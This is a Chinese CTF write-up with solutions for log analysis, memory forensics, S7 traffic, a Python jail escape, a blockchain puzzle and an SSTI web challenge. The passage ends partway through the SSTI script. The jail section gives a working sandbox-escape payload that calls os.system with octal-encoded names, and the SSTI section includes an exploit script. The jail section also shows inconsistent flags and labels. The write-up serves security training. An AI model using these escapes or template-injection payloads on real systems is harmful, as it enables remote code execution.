# Newstar_week3-5

# Week 3

# Misc 题目



# [Misc] 日志分析-盲辨海豚



## 题目信息

- **题目名称**: 日志分析-盲辨海豚

- **题目类型**: 日志分析、SQL盲注流量分析

- **文件格式**: .log 日志文件



## 解题步骤



### 1. 文件分析

分析日志文件时，我们注意到两种主要的响应模式：

- 大量返回状态为 `200 22` 的请求

- 少量返回状态为 `200 6` 的请求



在SQL盲注攻击中，`200 6` 的响应通常表示SQL查询条件为真（TRUE），而 `200 22` 表示查询条件为假（FALSE）。因此，我们重点关注返回 `200 6` 的请求，这些是成功的SQL注入尝试。



### 2. 数据处理

**工具使用**：

- Python




**处理步骤**：



#### 步骤1：提取成功注入的请求

```python

import re

from urllib.parse import unquote



def analyze_sql_log(log_file):

    """分析SQL盲注日志，提取成功注入的请求"""

    success_requests = []

   

    with open(log_file, 'r', encoding='utf-8') as f:

        for line in f:

            if '" 200 6' in line:  # 成功注入的标志

                url_match = re.search(r'GET\s+([^\s]+)', line)

                if url_match:

                    url = url_match.group(1)

                    decoded = unquote(url)  # URL解码

                    success_requests.append(decoded)

   

    return success_requests



# 执行分析

log_file = "blindsql.log"

success_requests = analyze_sql_log(log_file)

```



#### 步骤2：提取信息

从日志中提取出以下关键信息：



1. 数据库名: sqli (4个字符)

   - 1st char: 115 ('s')

   - 2nd char: 113 ('q')

   - 3rd char: 108 ('l')

   - 4th char: 105 ('i')



2. 表名: flag (4个字符)

   - 1st char: 102 ('f')

   - 2nd char: 108 ('l')

   - 3rd char: 97 ('a')

   - 4th char: 103 ('g')



3. 列名: flag (4个字符)

   - 1st char: 102 ('f')

   - 2nd char: 108 ('l')

   - 3rd char: 97 ('a')

   - 4th char: 103 ('g')



#### 步骤3：提取flag字符数据

从日志中提取flag的ASCII码值并转换为字符：



```

位置 1: 102 ('f')

位置 2: 108 ('l')

位置 3: 97 ('a')

位置 4: 103 ('g')

位置 5: 123 ('{')

位置 6: 83 ('S')

位置 7: 81 ('Q')

位置 8: 76 ('L')

位置 9: 95 ('_')

位置 10: 105 ('i')

位置 11: 110 ('n')

位置 12: 106 ('j')

位置 13: 101 ('e')

位置 14: 99 ('c')

位置 15: 116 ('t')

位置 16: 105 ('i')

位置 17: 111 ('o')

位置 18: 110 ('n')

位置 19: 95 ('_')

位置 20: 108 ('l')

位置 21: 111 ('o')

位置 22: 103 ('g')

位置 23: 115 ('s')

位置 24: 95 ('_')

位置 25: 97 ('a')

位置 26: 114 ('r')

位置 27: 101 ('e')

位置 28: 95 ('_')

位置 29: 118 ('v')

位置 30: 101 ('e')

位置 31: 114 ('r')

位置 32: 121 ('y')

位置 33: 95 ('_')

位置 34: 101 ('e')

位置 35: 97 ('a')

位置 36: 115 ('s')

位置 37: 121 ('y')

位置 38: 125 ('}')

```



#### 步骤4：组合flag

按位置顺序组合所有字符：

```

位置 1-4:  f l a g

位置 5:    {

位置 6-37: SQL_injection_logs_are_very_easy

位置 38:   }

```



### 4. 获取Flag

```

flag{SQL_injection_logs_are_very_easy}

```

---



# [Misc] 内存取证-Windows篇



## 题目信息

- **题目名称**: 内存取证-Windows篇  

- **题目类型**: 内存取证、数字取证

- **文件格式**: .raw 内存镜像文件

- **工具要求**: Volatility2, Kali Linux



## 解题步骤



### 1. 环境准备

首先在Kali Linux中安装并配置Volatility2：



```bash

wget http://downloads.volatilityfoundation.org/releases/2.6/volatility_2.6_lin64_standalone.zip

unzip volatility_2.6_lin64_standalone.zip



echo '#!/bin/bash' > ~/Desktop/vol2

echo '~/Desktop/volatility/volatility_2.6_lin64_standalone/volatility_2.6_lin64_standalone "$@"' >> ~/Desktop/vol2

chmod +x ~/Desktop/vol2

```



### 2: 识别内存镜像信息

```bash

~/Desktop/vol2 -f hellohacker.raw imageinfo

```

**输出结果**:

```

Volatility Foundation Volatility Framework 2.6

INFO    : volatility.debug    : Determining profile based on KDBG search...




          Suggested Profile(s) : Win7SP1x64, Win7SP0x64, Win2008R2SP0x64, Win2008R2SP1x64_23418, Win2008R2SP1x64, Win7SP1x64_23418

                     AS Layer1 : WindowsAMD64PagedMemory (Kernel AS)

                     AS Layer2 : FileAddressSpace (/home/kali/Desktop/hellohacker.raw)

                      PAE type : No PAE

                           DTB : 0x187000L

                          KDBG : 0xf8000403e120L

          Number of Processors : 2

     Image Type (Service Pack) : 1

                KPCR for CPU 0 : 0xfffff80004040000L

                KPCR for CPU 1 : 0xfffff88004500000L

             KUSER_SHARED_DATA : 0xfffff78000000000L

           Image date and time : 2025-09-30 11:32:54 UTC+0000

     Image local date and time : 2025-09-30 19:32:54 +0800



```

确定使用 `Win7SP1x64` 作为profile。



### 3. 数据提取

#### 步骤1：分析恶意进程路径

查找恶意进程网络连接

```bash

~/Desktop/vol2 -f hellohacker.raw --profile=Win7SP1x64 netscan

```

**关键发现**:

```

TCPv4    192.168.20.131:49158   125.216.248.74:11451   ESTABLISHED      2864     svchost.exe

```

**答案1**: `125.216.248.74:11451`



#### 步骤2：分析恶意进程路径

```bash

~/Desktop/vol2 -f hellohacker.raw --profile=Win7SP1x64 cmdline | grep -A5 -B5 2864

```

**输出结果**:

```

Volatility Foundation Volatility Framework 2.6

Command line : "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe" -n vmusr

************************************************************************

svchost.exe pid:   2500

Command line : "C:\Windows\Temp\svchost.exe"

************************************************************************

svchost.exe pid:   2864

Command line : "C:\Windows\Temp\svchost.exe"

************************************************************************

dllhost.exe pid:   2428

Command line : C:\Windows\system32\DllHost.exe /Processid:{E10F6C3A-F1AE-4ADC-AA9D-2FE65525666E}

************************************************************************



```

**答案2**: `temp`



#### 步骤3：提取用户密码哈希

```bash

~/Desktop/vol2 -f hellohacker.raw --profile=Win7SP1x64 hashdump

```

**输出结果**:

```

JustAGuestAwA:1000:aad3b435b51404eeaad3b435b51404ee:3008c87294511142799dca1191e69a0f:::

```



### 步骤4: 破解NTLM哈希

使用cmd5.com破解哈希：

- **哈希值**: `3008c87294511142799dca1191e69a0f`

- **破解结果**: `admin123`



**答案3**: `admin123`



#### 步骤5：获取计算机主机名

```bash

~/Desktop/vol2 -f hellohacker.raw --profile=Win7SP1x64 printkey -K "ControlSet001\Control\ComputerName\ComputerName"

```

**输出结果**:

```

REG_SZ        ComputerName    : (S) ARISAMIK

```

**答案4**: `arisamik`



### 3. 数据处理

**数据组合规则**：

- 将所有提取的信息用下划线连接

- 统一转换为小写字母

- 按照题目要求的组合



### 4. 获取Flag

```

flag{125.216.248.74:11451_temp_admin123_arisamik}

```

---



# [Misc] 流量分析-S7的秘密



## 题目信息

- **题目名称**: 流量分析 - S7的秘密

- **题目类型**: 流量分析

- **文件格式**: pcapng



## 解题步骤

(參考: `https://blog.csdn.net/song123sh/article/details/128388384`)

### 1. 文件分析

使用 Wireshark 打开 `S7的秘密.pcapng`，发现多个 **Write Var** 请求包

用 Wireshark 打开 `S7的秘密.pcapng`，可以看到如下会话：



```

No. Time    Source  Destination Protocol    Length  Info

1   0.000000    192.168.0.100   192.168.0.25    S7COMM  79  ROSCTR:[Job     ] Function:[Setup communication]

2   0.000121    192.168.0.25    192.168.0.100   S7COMM  81  ROSCTR:[Ack_Data] Function:[Setup communication]

3   0.003838    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

4   0.004208    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

5   0.505517    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

6   0.505771    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

7   1.007796    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

8   1.008103    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

9   1.510520    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

10  1.510782    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

11  2.013054    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

12  2.013296    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

13  2.515651    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

14  2.515980    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

15  3.018059    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

16  3.018290    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

17  3.520787    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

18  3.521050    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

19  4.023475    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

20  4.023729    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

21  4.526009    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

22  4.526265    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

23  5.028397    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

24  5.028645    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

25  5.530955    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

26  5.531209    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

27  6.033344    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

28  6.033615    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

29  6.536369    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

30  6.536697    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]

31  7.039108    192.168.0.100   192.168.0.25    S7COMM  91  ROSCTR:[Job     ] Function:[Write Var]

32  7.039346    192.168.0.25    192.168.0.100   S7COMM  76  ROSCTR:[Ack_Data] Function:[Write Var]



```



- **Frame 1, 2**：连接建立（Setup communication）

- **Frame 3, 5, 7, …, 31**：[Job     ] Function:[Write Var]请求，写入数据

- **Frame 4, 6, 8, …, 32**：[Ack_Data] Function:[Write Var]请求，接收数据



### 2. 数据处理

选中 **Frame 3**，展开协议树：



```

S7 Communication

    Header: (Job)

    Parameter: (Write Var)

        Function: Write Var (0x05)

        Item count: 1

        Item [1]: (DB 1.DBX 0.0 BYTE 2)

    Data

        Item [1]: (Reserved)

            Return code: Reserved (0x00)

            Transport size: BYTE/WORD/DWORD (0x04)

            Length: 2

            Data: 0049

```



- **DB 地址**：`DB 1.DBX 0.0`

- **数据**：`0049`  

  - 第一个字节 `00`

  - 第二个字节 `49` 是 ASCII 字符 `I`



收集所有 Write Var 包的数据



依次查看每个 Write Var 包（Frame 3, 5, 7, …, 31），记录 **DB 地址** 和 **数据字节**：

```

S7 Communication

    Header: (Job)

    Parameter: (Write Var)

        Function: Write Var (0x05)

        Item count: 1

        Item [1]: (DB 1.DBX 0.0 BYTE 2)   ← 这里就是 DB 地址

```



| Frame | DB Address    | Data (Hex) | ASCII |

|-------|---------------|------------|-------|

| 3     | DB1.DBX0.0    | 0049       | I     |

| 5     | DB1.DBX14.0   | 0070       | p     |

| 7     | DB1.DBX4.0    | 004f       | O     |

| 9     | DB1.DBX20.0   | 0074       | t     |

| 11    | DB1.DBX22.0   | 0061       | a     |

| 13    | DB1.DBX26.0   | 0074       | t     |

| 15    | DB1.DBX24.0   | 006e       | n     |

| 17    | DB1.DBX28.0   | 0021       | !     |

| 19    | DB1.DBX16.0   | 006f       | o     |

| 21    | DB1.DBX2.0    | 0049       | I     |

| 23    | DB1.DBX6.0    | 0054       | T     |

| 25    | DB1.DBX18.0   | 0072       | r     |

| 27    | DB1.DBX12.0   | 006d       | m     |

| 29    | DB1.DBX8.0    | 005f       | _     |

| 31    | DB1.DBX10.0   | 0069       | i     |



---



### 4. 按时间顺序拼接



如果按 Frame 顺序拼接，得到：  

`IpOtatn!oITrm_i`  

这看起来像乱码，不是有效信息。



---



### 5. 按 DB 地址升序排序



将上表按 **DB 地址** 从小到大排序：



| DB Address | ASCII |

|------------|-------|

| DB1.DBX0.0  | I     |

| DB1.DBX2.0  | I     |

| DB1.DBX4.0  | O     |

| DB1.DBX6.0  | T     |

| DB1.DBX8.0  | _     |

| DB1.DBX10.0 | i     |

| DB1.DBX12.0 | m     |

| DB1.DBX14.0 | p     |

| DB1.DBX16.0 | o     |

| DB1.DBX18.0 | r     |

| DB1.DBX20.0 | t     |

| DB1.DBX22.0 | a     |

| DB1.DBX24.0 | n     |

| DB1.DBX26.0 | t     |

| DB1.DBX28.0 | !     |



得到字符串：  

`IIOT_important!`



### 4. 获取Flag

```

flag{IIOT_important!}

```

---



# [Misc] jail-evil eval



## 题目信息

- **题目名称**: jail-evil eval

- **题目类型**: 沙盒逃逸

- **文件格式**: Python Jail



## 解题步骤

(參考: `https://dummykitty.github.io/posts/python-%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8%E7%BB%95%E8%BF%87/`)

### 1. 环境分析

```python

# 黑名单检测

BLACK_LIST = ["import", "os", "sys", "subprocess", "read", "open", "__"]



# 可用函数

eval(user_input, {"__builtins__": {}}, {"print": print, "eval": eval, "exit": exit, "help": help})

```



### 2. 绕过限制

**黑名单绕过**: 使用字符串拼接绕过 `__` 检测



**编码绕过**: 使用八进制编码绕过 `system` 检测



**处理步骤**:



1. **获取help的类**:

```python

>>> eval("help." + "_" + "_class_" + "_")

>>> # 执行成功，没有 "Access Denied"

```



2. **获取object基类**:

```python

>>> eval("print(help." + "_" + "_class_" + "_." + "_" + "_mro_" + "_)")

(<class '_sitebuiltins._Helper'>, <class 'object'>)

```



3. **获取所有子类**:

```python

>>> eval("print(help." + "_" + "_class_" + "_." + "_" + "_mro_" + "_[1]." + "_" + "_subclasses_" + "_())")

[<class 'type'>, <class 'async_generator'>, <class 'int'>, <class 'bytearray_iterator'>, <class 'bytearray'>, <class 'bytes_iterator'>, <class 'bytes'>, <class 'builtin_function_or_method'>, <class 'callable_iterator'>, <class 'PyCapsule'>, <class 'cell'>, <class 'classmethod_descriptor'>, <class 'classmethod'>, <class 'code'>, <class 'complex'>, <class 'coroutine'>, <class 'dict_items'>, <class 'dict_itemiterator'>, <class 'dict_keyiterator'>, <class 'dict_valueiterator'>, <class 'dict_keys'>, <class 'mappingproxy'>, <class 'dict_reverseitemiterator'>, <class 'dict_reversekeyiterator'>, <class 'dict_reversevalueiterator'>, <class 'dict_values'>, <class 'dict'>, <class 'ellipsis'>, <class 'enumerate'>, <class 'float'>, <class 'frame'>, <class 'frozenset'>, <class 'function'>, <class 'generator'>, <class 'getset_descriptor'>, <class 'instancemethod'>, <class 'list_iterator'>, <class 'list_reverseiterator'>, <class 'list'>, <class 'longrange_iterator'>, <class 'member_descriptor'>, <class 'memoryview'>, <class 'method_descriptor'>, <class 'method'>, <class 'moduledef'>, <class 'module'>, <class 'odict_iterator'>, <class 'pickle.PickleBuffer'>, <class 'property'>, <class 'range_iterator'>, <class 'range'>, <class 'reversed'>, <class 'symtable entry'>, <class 'iterator'>, <class 'set_iterator'>, <class 'set'>, <class 'slice'>, <class 'staticmethod'>, <class 'stderrprinter'>, <class 'super'>, <class 'traceback'>, <class 'tuple_iterator'>, <class 'tuple'>, <class 'str_iterator'>, <class 'str'>, <class 'wrapper_descriptor'>, <class 'types.GenericAlias'>, <class 'anext_awaitable'>, <class 'async_generator_asend'>, <class 'async_generator_athrow'>, <class 'async_generator_wrapped_value'>, <class 'coroutine_wrapper'>, <class 'InterpreterID'>, <class 'managedbuffer'>, <class 'method-wrapper'>, <class 'types.SimpleNamespace'>, <class 'NoneType'>, <class 'NotImplementedType'>, <class 'weakref.CallableProxyType'>, <class 'weakref.ProxyType'>, <class 'weakref.ReferenceType'>, <class 'types.UnionType'>, <class 'EncodingMap'>, <class 'fieldnameiterator'>, <class 'formatteriterator'>, <class 'BaseException'>, <class 'hamt'>, <class 'hamt_array_node'>, <class 'hamt_bitmap_node'>, <class 'hamt_collision_node'>, <class 'keys'>, <class 'values'>, <class 'items'>, <class '_contextvars.Context'>, <class '_contextvars.ContextVar'>, <class '_contextvars.Token'>, <class 'Token.MISSING'>, <class 'filter'>, <class 'map'>, <class 'zip'>, <class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib.BuiltinImporter'>, <class '_frozen_importlib.FrozenImporter'>, <class '_frozen_importlib._ImportLockContext'>, <class '_thread.lock'>, <class '_thread.RLock'>, <class '_thread._localdummy'>, <class '_thread._local'>, <class '_io._IOBase'>, <class '_io._BytesIOBuffer'>, <class '_io.IncrementalNewlineDecoder'>, <class 'posix.ScandirIterator'>, <class 'posix.DirEntry'>, <class '_frozen_importlib_external.WindowsRegistryFinder'>, <class '_frozen_importlib_external._LoaderBasics'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.PathFinder'>, <class '_frozen_importlib_external.FileFinder'>, <class 'ast.AST'>, <class 'codecs.Codec'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class '_abc._abc_data'>, <class 'abc.ABC'>, <class 'collections.abc.Hashable'>, <class 'collections.abc.Awaitable'>, <class 'collections.abc.AsyncIterable'>, <class 'collections.abc.Iterable'>, <class 'collections.abc.Sized'>, <class 'collections.abc.Container'>, <class 'collections.abc.Callable'>, <class 'genericpath.ALLOW_MISSING'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class '_sitebuiltins._Helper'>, <class '_distutils_hack._TrivialRe'>, <class '_distutils_hack.DistutilsMetaFinder'>, <class '_distutils_hack.shim'>]

```



4. **找到warnings.catch_warnings类(索引139)**:

```python

>>> eval("print(help." + "_" + "_class_" + "_." + "_" + "_mro_" + "_[1]." + "_" + "_subclasses_" + "_()[139]." + "_" + "_name_" + "_)")

_wrap_close

```



5. **访问__globals__获取系统函数**:

```python

>>> eval("print(help." + "_" + "_class_" + "_." + "_" + "_mro_" + "_[1]." + "_" + "_subclasses_" + "_()[139]." + "_" + "_init_" + "_." + "_" + "_globals_" + "_.keys())")

dict_keys(['__name__', '__doc__', '__package__', '__loader__', '__spec__', '__file__', '__cached__', '__builtins__', 'abc', 'sys', 'st', '_check_methods', 'GenericAlias', '__all__', '_exists', '_get_exports_list', 'name', 'linesep', 'stat', 'access', 'ttyname', 'chdir', 'chmod', 'fchmod', 'chown', 'fchown', 'lchown', 'chroot', 'ctermid', 'getcwd', 'getcwdb', 'link', 'listdir', 'lstat', 'mkdir', 'nice', 'getpriority', 'setpriority', 'posix_spawn', 'posix_spawnp', 'readlink', 'copy_file_range', 'splice', 'rename', 'replace', 'rmdir', 'symlink', 'system', 'umask', 'uname', 'unlink', 'remove', 'utime', 'times', 'execv', 'execve', 'fork', 'register_at_fork', 'sched_get_priority_max', 'sched_get_priority_min', 'sched_getparam', 'sched_getscheduler', 'sched_rr_get_interval', 'sched_setparam', 'sched_setscheduler', 'sched_yield', 'sched_setaffinity', 'sched_getaffinity', 'openpty', 'forkpty', 'getegid', 'geteuid', 'getgid', 'getgrouplist', 'getgroups', 'getpid', 'getpgrp', 'getppid', 'getuid', 'getlogin', 'kill', 'killpg', 'setuid', 'seteuid', 'setreuid', 'setgid', 'setegid', 'setregid', 'setgroups', 'initgroups', 'getpgid', 'setpgrp', 'wait', 'wait3', 'wait4', 'waitid', 'waitpid', 'pidfd_open', 'getsid', 'setsid', 'setpgid', 'tcgetpgrp', 'tcsetpgrp', 'open', 'close', 'closerange', 'device_encoding', 'dup', 'dup2', 'lockf', 'lseek', 'read', 'readv', 'pread', 'preadv', 'write', 'writev', 'pwrite', 'pwritev', 'sendfile', 'fstat', 'isatty', 'pipe', 'pipe2', 'mkfifo', 'mknod', 'major', 'minor', 'makedev', 'ftruncate', 'truncate', 'posix_fallocate', 'posix_fadvise', 'putenv', 'unsetenv', 'strerror', 'fchdir', 'fsync', 'sync', 'fdatasync', 'WCOREDUMP', 'WIFCONTINUED', 'WIFSTOPPED', 'WIFSIGNALED', 'WIFEXITED', 'WEXITSTATUS', 'WTERMSIG', 'WSTOPSIG', 'fstatvfs', 'statvfs', 'confstr', 'sysconf', 'fpathconf', 'pathconf', 'abort', 'getloadavg', 'urandom', 'setresuid', 'setresgid', 'getresuid', 'getresgid', 'getxattr', 'setxattr', 'removexattr', 'listxattr', 'get_terminal_size', 'cpu_count', 'get_inheritable', 'set_inheritable', 'get_blocking', 'set_blocking', 'scandir', 'fspath', 'getrandom', 'memfd_create', 'eventfd', 'eventfd_read', 'eventfd_write', 'waitstatus_to_exitcode', 'environ', 'F_OK', 'R_OK', 'W_OK', 'X_OK', 'NGROUPS_MAX', 'TMP_MAX', 'WCONTINUED', 'WNOHANG', 'WUNTRACED', 'O_RDONLY', 'O_WRONLY', 'O_RDWR', 'O_NDELAY', 'O_NONBLOCK', 'O_APPEND', 'O_DSYNC', 'O_RSYNC', 'O_SYNC', 'O_NOCTTY', 'O_CREAT', 'O_EXCL', 'O_TRUNC', 'O_LARGEFILE', 'O_PATH', 'O_TMPFILE', 'PRIO_PROCESS', 'PRIO_PGRP', 'PRIO_USER', 'O_CLOEXEC', 'O_ACCMODE', 'O_FSYNC', 'SEEK_HOLE', 'SEEK_DATA', 'O_ASYNC', 'O_DIRECT', 'O_DIRECTORY', 'O_NOFOLLOW', 'O_NOATIME', 'EX_OK', 'EX_USAGE', 'EX_DATAERR', 'EX_NOINPUT', 'EX_NOUSER', 'EX_NOHOST', 'EX_UNAVAILABLE', 'EX_SOFTWARE', 'EX_OSERR', 'EX_OSFILE', 'EX_CANTCREAT', 'EX_IOERR', 'EX_TEMPFAIL', 'EX_PROTOCOL', 'EX_NOPERM', 'EX_CONFIG', 'ST_RDONLY', 'ST_NOSUID', 'ST_NODEV', 'ST_NOEXEC', 'ST_SYNCHRONOUS', 'ST_MANDLOCK', 'ST_WRITE', 'ST_APPEND', 'ST_NOATIME', 'ST_NODIRATIME', 'ST_RELATIME', 'POSIX_FADV_NORMAL', 'POSIX_FADV_SEQUENTIAL', 'POSIX_FADV_RANDOM', 'POSIX_FADV_NOREUSE', 'POSIX_FADV_WILLNEED', 'POSIX_FADV_DONTNEED', 'P_PID', 'P_PGID', 'P_ALL', 'P_PIDFD', 'WEXITED', 'WNOWAIT', 'WSTOPPED', 'CLD_EXITED', 'CLD_KILLED', 'CLD_DUMPED', 'CLD_TRAPPED', 'CLD_STOPPED', 'CLD_CONTINUED', 'F_LOCK', 'F_TLOCK', 'F_ULOCK', 'F_TEST', 'RWF_DSYNC', 'RWF_HIPRI', 'RWF_SYNC', 'RWF_NOWAIT', 'RWF_APPEND', 'SPLICE_F_MOVE', 'SPLICE_F_NONBLOCK', 'SPLICE_F_MORE', 'POSIX_SPAWN_OPEN', 'POSIX_SPAWN_CLOSE', 'POSIX_SPAWN_DUP2', 'SCHED_OTHER', 'SCHED_FIFO', 'SCHED_RR', 'SCHED_BATCH', 'SCHED_IDLE', 'SCHED_RESET_ON_FORK', 'XATTR_CREATE', 'XATTR_REPLACE', 'XATTR_SIZE_MAX', 'RTLD_LAZY', 'RTLD_NOW', 'RTLD_GLOBAL', 'RTLD_LOCAL', 'RTLD_NODELETE', 'RTLD_NOLOAD', 'RTLD_DEEPBIND', 'GRND_RANDOM', 'GRND_NONBLOCK', 'MFD_CLOEXEC', 'MFD_ALLOW_SEALING', 'MFD_HUGETLB', 'MFD_HUGE_SHIFT', 'MFD_HUGE_MASK', 'MFD_HUGE_64KB', 'MFD_HUGE_512KB', 'MFD_HUGE_1MB', 'MFD_HUGE_2MB', 'MFD_HUGE_8MB', 'MFD_HUGE_16MB', 'MFD_HUGE_32MB', 'MFD_HUGE_256MB', 'MFD_HUGE_512MB', 'MFD_HUGE_1GB', 'MFD_HUGE_2GB', 'MFD_HUGE_16GB', 'EFD_CLOEXEC', 'EFD_NONBLOCK', 'EFD_SEMAPHORE', 'pathconf_names', 'confstr_names', 'sysconf_names', 'error', 'waitid_result', 'stat_result', 'statvfs_result', 'sched_param', 'terminal_size', 'DirEntry', 'times_result', 'uname_result', '_exit', 'path', 'curdir', 'pardir', 'sep', 'pathsep', 'defpath', 'extsep', 'altsep', 'devnull', 'supports_dir_fd', 'supports_effective_ids', 'supports_fd', 'supports_follow_symlinks', 'SEEK_SET', 'SEEK_CUR', 'SEEK_END', 'makedirs', 'removedirs', 'renames', 'walk', '_walk', 'fwalk', '_fwalk', 'execl', 'execle', 'execlp', 'execlpe', 'execvp', 'execvpe', '_execvpe', 'get_exec_path', 'MutableMapping', 'Mapping', '_Environ', 'getenv', 'supports_bytes_environ', 'environb', 'getenvb', 'fsencode', 'fsdecode', 'P_WAIT', 'P_NOWAIT', 'P_NOWAITO', '_spawnvef', 'spawnv', 'spawnve', 'spawnvp', 'spawnvpe', 'spawnl', 'spawnle', 'spawnlp', 'spawnlpe', 'popen', '_wrap_close', 'fdopen', '_fspath', 'PathLike'])

```



6. **使用八进制编码绕过system检测**:

```python

# system -> \163\171\163\164\145\155

```



### 4. 最终Payload

```python

>>> eval("print(help." + "_" + "_class_" + "_." + "_" + "_mro_" + "_[1]." + "_" + "_subclasses_" + "_()[139]." + "_" + "_init_" + "_." + "_" + "_globals_" + "_['\\163\\171\\163\\164\\145\\155']('cat flag'))")

flag{21d70f90-f964-4907-8fce-6cec3cec87fa}

0

```



### 5. 获取Flag

```

flag{8399b785-9cc6-40df-87be-bd3d68d528d1}

```

---



# [Misc] 区块链-以太坊的约定



## 题目信息

- **题目名称**: 区块链-以太坊的约定

- **题目类型**: Misc

- **文件格式**: .sol



## 解题步骤

### 1. 数据提取

**助记词信息**:

- MetaMask默认使用12个单词的助记词 (`https://support.metamask.io/zh-cn/start/user-guide-secret-recovery-phrase-password-and-private-keys/`)



**交易记录**:



`https://www.oklink.com/zh-hans/sepolia/address/0x949f8fc083006cc5fb51da693a57d63eec90c675`

- 地址最早交易时间: 2024年6月14日



**Gwei换算**:

- 1145141919810 Gwei = 1145 ETH



### 3. 合约分析

**工具使用**:

- VS code

```sol

// SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;



contract SimpleOperation {

    function getResult() public pure returns (string memory) {

        uint a = 10;

        uint b = 5;

        uint sum = a + b;

        uint product = a * b;

        if (sum > product) {

        }

        return "solidity";

    }

}

```

- 简单分析，大概预判返回结果为 "`solidity`"



### 4. 获取Flag

将四个部分的答案用下划线拼接：

```

12_1145_20240614_solidity

```



最终Flag:

```

flag{12_1145_20240614_solidity}

```

---



# [Web] who's sti



## 题目信息

- **题目名称**: who's sti

- **URL**: https://eci-2zecenrwk2mewi0w8ssb.cloudeci1.ichunqiu.com:5000/



## 解题步骤



### 1. 网站分析

**页面功能**:

- 首页显示需要调用的5个随机函数

- 通过POST提交SSTI payload

- 如果payload中调用了所有目标函数，返回flag



### 2. 漏洞挖掘

参考: `https://hello-ctf.com/hc-web/ssti/#python`



**测试Payload**:

```

测试1: {{7*7}}  // 确认SSTI存在

测试2: {{lipsum.__globals__}}  // 访问全局对象

```



**漏洞确认**:

- 存在服务器端模板注入漏洞



### 3. 漏洞利用

**利用思路**:

1. 首先获取需要调用的5个随机函数

2. 通过SSTI调用这些函数：

   - 使用 `lipsum.__globals__['__builtins__']['__import__']()` 导入模块

   - 调用对应的目标函数

3. 在一次请求中调用所有目标函数，触发flag返回条件



**利用代码**:

```python

import requests

import re



def exploit():

    url = "ttps://eci-2zecenrwk2mewi0w8ssb.cloudeci1.ichunqiu.com:5000/"

   

    # 获取需要调用的函数

    resp = requests.get(url)

    funcs = re.findall(r'<p>([a-zA-Z_]+)</p>', resp.text)

    print(f"需要调用的函数: {funcs}")

   

    # 构造SSTI payload

    payload_parts = []

   

    for func in funcs:

        if func == 'fmean':

            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('statistics').fmean([1,2,3])}}")

        elif func == 'findall':

            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('re').findall('test','testtest')}}")

        elif func == 'load':

            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('pickle').loads(lipsum.__globals__['__builtins__']['__import__']('pickle').dumps('test'))}}")

        elif func == 'randint':

            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('random').randint(1,100)}}")

        elif func == 'search':

            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('re').search('test','testtest')}}")

        elif func == 'get_close_matches':

            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('difflib').get_close_matches('test',['test','demo'])}}")

        elif func == 'dedent':

            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('textwrap').dedent('  test')}}")

        elif func == 'listdir':

            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('os').listdir('.')}}")

        elif func == 'sum':

            payload_parts.append("{{sum([1,2,3])}}")

        elif func == 'mean':

